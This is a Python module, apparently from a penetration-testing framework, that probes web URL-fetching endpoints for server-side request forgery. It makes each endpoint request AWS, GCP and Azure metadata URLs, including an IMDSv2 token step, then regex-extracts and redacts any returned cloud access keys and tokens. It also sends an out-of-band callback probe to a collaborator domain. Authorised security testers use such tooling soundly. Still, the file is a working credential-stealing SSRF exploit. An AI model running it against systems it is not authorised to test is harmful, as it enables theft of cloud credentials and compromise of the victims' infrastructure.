#!/usr/bin/env python3
"""ssrf_proof.py - prove SSRF by extracting cloud metadata, not by string luck.

Methodology:
  * Evidence-first (zgsfsec): extract the credential/token and redact it in the
    report; "reflected the word region" is not proof.
  * Invariant: a URL-fetching endpoint must not reach link-local metadata.

Config (--ssrf ssrf.json):

{
  "confirm": true,
  "clouds": ["aws"],
  "metadata_base": "http://169.254.169.254",
  "requests": [
    {"method": "GET",  "path": "/api/fetch", "param": "url"},
    {"method": "POST", "path": "/api/proxy", "param": "url"}
  ]
}

OOB: without a collaborator listener the module cannot confirm blind SSRF, so
it reports that a probe was sent rather than claiming a finding.
"""
import json
import re
from typing import List
from urllib.parse import urljoin

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

FINDINGS = []

AWS_ROLE = "/latest/meta-data/iam/security-credentials/"
AWS_INSTANCE = "/latest/meta-data/instance-id"
AWS_TOKEN = "/latest/api/token"
GCP_TOKEN = ("http://metadata.google.internal/computeMetadata/v1/instance/"
             "service-accounts/default/token")
AZURE_TOKEN = ("http://169.254.169.254/metadata/identity/oauth2/token"
               "?api-version=2018-02-01&resource=https://management.azure.com/")

SECRET_PATTERNS = {
    "aws_access_key": r'"?AccessKeyId"?\s*[:=]\s*"?([A-Z0-9]{16,})"?',
    "aws_secret": r'"?SecretAccessKey"?\s*[:=]\s*"?([A-Za-z0-9/+=]{20,})"?',
    "aws_token": r'"?Token"?\s*[:=]\s*"?([A-Za-z0-9/+=._-]{20,})"?',
    "gcp_token": r'"?access_token"?\s*[:=]\s*"?([A-Za-z0-9._-]{20,})"?',
}


def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "ssrf_proof", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:500]}
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)


def _redact(value):
    if len(value) <= 6:
        return "***"
    return value[:4] + "…" + value[-2:]


def _send(session, base, spec, value, headers=None):
    method = spec.get("method", "GET").upper()
    path = spec.get("path", "/")
    url = path if path.startswith(("http://", "https://")) else urljoin(base, path)
    param = spec.get("param", "url")
    try:
        if method == "GET":
            return session.get(url, params={param: value}, headers=headers or {},
                               timeout=15, verify=False, allow_redirects=False)
        return session.request(method, url, json={param: value},
                               headers=headers or {}, timeout=15, verify=False,
                               allow_redirects=False)
    except Exception:  # noqa: BLE001
        return None


def _probe(session, base, spec, label, value, headers=None):
    r = _send(session, base, spec, value, headers=headers)
    if r is None:
        return
    text = r.text or ""
    for name, pattern in SECRET_PATTERNS.items():
        m = re.search(pattern, text)
        if m:
            finding("CRITICAL", f"SSRF -> cloud credential ({name}) via {label}",
                    urljoin(base, spec.get("path", "/")),
                    f"extracted {name}; value redacted in evidence",
                    _redact(m.group(1)))
            return
    for marker in ("instance-id", "ami-id", "security-credentials",
                   "iam/security-credentials"):
        if marker in text:
            finding("HIGH", f"SSRF reaches cloud metadata via {label}",
                    urljoin(base, spec.get("path", "/")),
                    f"metadata marker '{marker}' returned", text[:300])
            return


def run(targets: List[str], auth_token: str = None, ssrf: str = None,
        oob_domain: str = None):
    if not ssrf:
        print("[SKIP] ssrf_proof: no --ssrf config", flush=True)
        return []
    try:
        with open(ssrf) as fh:
            cfg = json.load(fh)
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] ssrf_proof: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True:
        print("[REFUSE] ssrf_proof: confirm is not true", flush=True)
        return []

    clouds = cfg.get("clouds", ["aws"])
    metadata_base = cfg.get("metadata_base", "http://169.254.169.254")

    for base in targets:
        ok, why = probe_reachable(requests.Session(), base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue

        for spec in cfg.get("requests", []):
            session = requests.Session()
            session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
            if auth_token:
                session.headers["Authorization"] = f"Bearer {auth_token}"

            if "aws" in clouds:
                _probe(session, base, spec, "aws-instance",
                       metadata_base + AWS_INSTANCE)
                _probe(session, base, spec, "aws-role-list",
                       metadata_base + AWS_ROLE)
                # IMDSv2 token, then a creds read carrying it if the proxy
                # forwards headers.
                tok = _send(session, base, spec, metadata_base + AWS_TOKEN,
                            headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
                if tok is not None and tok.text.strip().startswith(("AQ", "AQAAA")):
                    _probe(session, base, spec, "aws-role-cred",
                           metadata_base + AWS_ROLE,
                           headers={"X-aws-ec2-metadata-token": tok.text.strip()})

            if "gcp" in clouds:
                _probe(session, base, spec, "gcp-token", GCP_TOKEN,
                       headers={"Metadata-Flavor": "Google"})

            if "azure" in clouds:
                _probe(session, base, spec, "azure-token", AZURE_TOKEN,
                       headers={"Metadata": "true"})

            if oob_domain:
                probe = f"http://ssrf-{abs(hash((base, spec.get('path', '')))) % 100000}.{oob_domain}/"
                r = _send(session, base, spec, probe)
                if r is not None:
                    print(f"[i] ssrf_proof: OOB probe sent ({probe}); check the "
                          f"collaborator for a callback", flush=True)

    return FINDINGS


if __name__ == "__main__":  # pragma: no cover
    import sys
    print(run(sys.argv[1:]))
